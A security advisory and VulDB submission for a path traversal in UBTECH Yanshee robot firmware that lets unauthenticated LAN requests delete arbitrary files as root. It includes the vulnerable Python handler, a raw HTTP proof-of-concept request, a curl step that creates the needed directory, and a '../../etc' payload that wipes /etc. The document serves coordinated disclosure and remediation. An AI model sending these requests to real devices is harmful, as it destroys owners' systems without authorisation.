# [CVE-TBD] UBTECH Yanshee v2.9.0.53 Path Traversal Leading to Arbitrary File Deletion as Root

## VulDB Submission Fields

- Vendor: UBTECH
- Product: Yanshee
- Version or Commit: v2.9.0.53 (yanshee_ota_v2.9.0.53_e5b4983f24d1efab22a20a4493afdcbd.tar.gz)
- Vulnerability: Path Traversal (CWE-22)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/ubtech-yanshee/02-vision-photo-delete-path-traversal
- Description:

```
A path traversal vulnerability was discovered in UBTECH Yanshee firmware v2.9.0.53. The unauthenticated apollo REST service on TCP port 9090 exposes DELETE /v1/visions/photos, which deletes the photo named in the JSON body. delete_vision_photo() in /opt/yanshee/lib/python2.7/dist-packages/apollo/controllers/visions_controller.py builds photo_dir = rospy.get_param('/apollo/path_photo') + '/' + body.name (the parameter is /tmp/photo), checks only os.path.exists(photo_dir), and then runs os.system('sudo rm -rf ' + photo_dir). The body.name value is never normalised, so ../ sequences escape /tmp/photo and the recursive deletion runs with root privileges; the distance to the filesystem root is only two levels, and the request {"name":"../../etc"} therefore resolves to /etc, whose existence satisfies the check. Because /tmp/photo only has to exist for the path to resolve, an attacker first creates it through the same unauthenticated API by posting any non-empty .jpg to /v1/visions/photosamples, which calls os.makedirs on the same parameter. Reproduction: create a scratch directory /tmp/yanshee_f2_canary on the target, then send the request in poc-request.txt, which is DELETE /v1/visions/photos with body {"name":"../../tmp/yanshee_f2_canary"}; the service answers HTTP 200 {"code":0,"msg":"Success"} and the directory is gone. With {"name":"../../etc"} the same request deletes the entire /etc directory as root. An unauthenticated attacker on the same LAN can destroy any file or directory on the robot, including the whole operating system. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H (8.1).
```

---

## Technical Disclosure

### Summary

The photo-deletion handler of the Yanshee REST API concatenates a
client-supplied name onto a fixed directory and passes the result to
`sudo rm -rf` through `os.system()`. The name is not normalised and is not
checked against the base directory, so `../` sequences escape `/tmp/photo` and
the recursive delete runs on an arbitrary path. The service runs as root, so
any path on the filesystem can be removed without authentication.

### Affected Product and Firmware

- Vendor: UBTECH Robotics
- Product: Yanshee humanoid educational robot (Raspberry Pi Compute Module 3)
- Firmware: v2.9.0.53, published as the NOOBS-style recovery/OTA package
  `yanshee_ota_v2.9.0.53_e5b4983f24d1efab22a20a4493afdcbd.tar.gz`
- Package SHA-256: `16c5cce6c3f10abf8bcd9c045f57b6dfdb1d930a63d264b59a8d8001738298c6`
- Root filesystem: Raspbian Stretch (kernel 4.14), 32-bit ARM (armv7l)
- Vulnerable component: `/opt/yanshee/lib/python2.7/dist-packages/apollo/controllers/visions_controller.py`,
  function `delete_vision_photo()`
- Service: apollo REST service on TCP 9090, basePath `/v1`, no authentication

### Vulnerability Details and Root Cause

```python
def delete_vision_photo(body):
    ...
    body = Name.from_dict(connexion.request.get_json())
    photo_dir_ubt = rospy.get_param("/apollo/path_photo") + "/" + body.name + ".ubt"
    photo_dir = rospy.get_param("/apollo/path_photo") + "/" + body.name
    if not os.path.exists(photo_dir):
        return CommonResponse(code=0, data='''{}''', msg='Success')
    cmd = "sudo rm -rf " + photo_dir
    cmd_ubt = "sudo rm -rf " + photo_dir_ubt
    os.system(cmd)      # delete photo cmd
    os.system(cmd_ubt)
```

`/apollo/path_photo` is set to `/tmp/photo` by
`/opt/yanshee/share/apollo/launch/apollo.launch`. The only validation of
`body.name` is `os.path.exists()`, which is satisfied by any resolvable path and
does not constrain the path to the photo directory. With
`body.name = "../../tmp/yanshee_f2_canary"` the value of `photo_dir` is
`/tmp/photo/../../tmp/yanshee_f2_canary`, which the kernel resolves to
`/tmp/yanshee_f2_canary`. With `body.name = "../../etc"` it resolves to `/etc`.

`os.system()` receives the concatenated string, so `sudo rm -rf` recurses
through the resolved directory. The apollo process is started by
`/etc/init.d/ubtedu-ros` as root (`Uid: 0 0 0 0`), and `/etc/sudoers.d/010_pi-nopasswd`
grants passwordless sudo, so the delete is performed with root privileges.

Precondition: `/tmp/photo` must exist for `..` to resolve. The same API can
create it without authentication: `post_visions_photo_samples()` calls
`os.makedirs()` on the same `/apollo/path_photo` parameter before saving the
upload. The endpoint returns an error afterwards because no
`face_database_task` ROS service is available, but the directory is created
before that call.

### Vulnerable Component / Function / Call Chain

```
DELETE /v1/visions/photos
  -> apollo.controllers.visions_controller.delete_vision_photo(body)
     -> photo_dir = "/tmp/photo" + "/" + body.name
     -> os.path.exists(photo_dir)          # only check
     -> os.system("sudo rm -rf " + photo_dir)   # sink, runs as root
```

Precondition creation:

```
POST /v1/visions/photosamples   (multipart, any non-empty .jpg)
  -> post_visions_photo_samples(file)
     -> os.makedirs("/tmp/photo")          # creates the base directory
```

### Authentication Requirements and Attack Conditions

- Authentication: none.
- Access: any host that can reach TCP 9090 on the robot.
- User interaction: none.
- Precondition: `/tmp/photo` exists, which the attacker creates remotely with a
  single unauthenticated request to `/v1/visions/photosamples`.

### Proof of Concept and Reproduction

`poc-request.txt` contains the raw HTTP request. Create the scratch directory on
the target first (this stands in for any valuable directory on the device):

```
mkdir /tmp/yanshee_f2_canary
```

Then send the request (replace `<host>`):

```
DELETE /v1/visions/photos HTTP/1.1
Host: <host>:9090
Content-Type: application/json
Content-Length: 38

{"name":"../../tmp/yanshee_f2_canary"}
```

If `/tmp/photo` does not exist yet, create it first:

```
curl -F 'file=@seed.jpg;filename=seed.jpg;type=image/jpeg' http://<host>:9090/v1/visions/photosamples
```

Normal-input control: `{"name":"yanshee_f2_canary"}` addresses
`/tmp/photo/yanshee_f2_canary`, which does not exist, so the handler returns the
same `{"code":0,"msg":"Success"}` response and deletes nothing.

### Observed Results and Evidence

```
HTTP/1.1 200 OK
Content-Type: application/json

{
  "code": 0,
  "data": "{}",
  "msg": "Success"
}
```

The root-owned scratch directory outside the photo directory is removed
(`ls: cannot access '/tmp/yanshee_f2_canary': No such file or directory`).

Control test performed on the same instance: while `/tmp/photo` did not exist,
the identical request left the scratch directory in place, because
`os.path.exists()` failed and the handler returned before reaching
`os.system()`; after `/tmp/photo` was created through the photo-sample upload
endpoint, the same request deleted it. This confirms that the vulnerable path is
`photo_dir` reaching `sudo rm -rf`, not any other side effect.

### Security Impact

An unauthenticated attacker on the same LAN deletes arbitrary files and
directories with root privileges. The path to the filesystem root is two levels
up (`/tmp/photo/../../`), so `{"name":"../../etc"}` recursively deletes `/etc`
and leaves the robot unbootable and unrecoverable without reflashing. Deleting
`/home/pi`, `/opt/yanshee` or `/var` has the same effect on a smaller scale. No
credentials or user interaction are required.

### CWE and CVSS Vector

- CWE-22: Improper Limitation of a Pathname to a Restricted Directory
  ('Path Traversal')
- CVSS 3.1: `AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` (8.1)

### Related CVEs / Novelty Analysis

NVD CVE API searches (`keywordSearch` for `Yanshee`, `UBTECH`, `Ubtech
Robotics`, `yanshee robot`) returned no entries, and no advisory or public
report describing this handler was found on GitHub or through general web
search. The defect is an unsanitised path in a recursive root delete, distinct
from the command-injection and file-write issues reported separately for the
same firmware (different endpoint, different sink, different fix).

### Suggested Remediation

- Resolve the requested path and verify it stays inside the photo directory:
  `p = os.path.realpath(os.path.join(photo_dir, name)); if not p.startswith(os.path.realpath(photo_dir) + os.sep): reject`.
- Reject names containing `/`, `..` or NUL bytes, and accept only an exact match
  against the entries returned by `os.listdir()` as the listing handler does.
- Replace `os.system("sudo rm -rf " + path)` with `shutil.rmtree()`/`os.remove()`
  on the validated path, and run the service as an unprivileged user.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested (`CVE-TBD`). This directory is the public advisory.
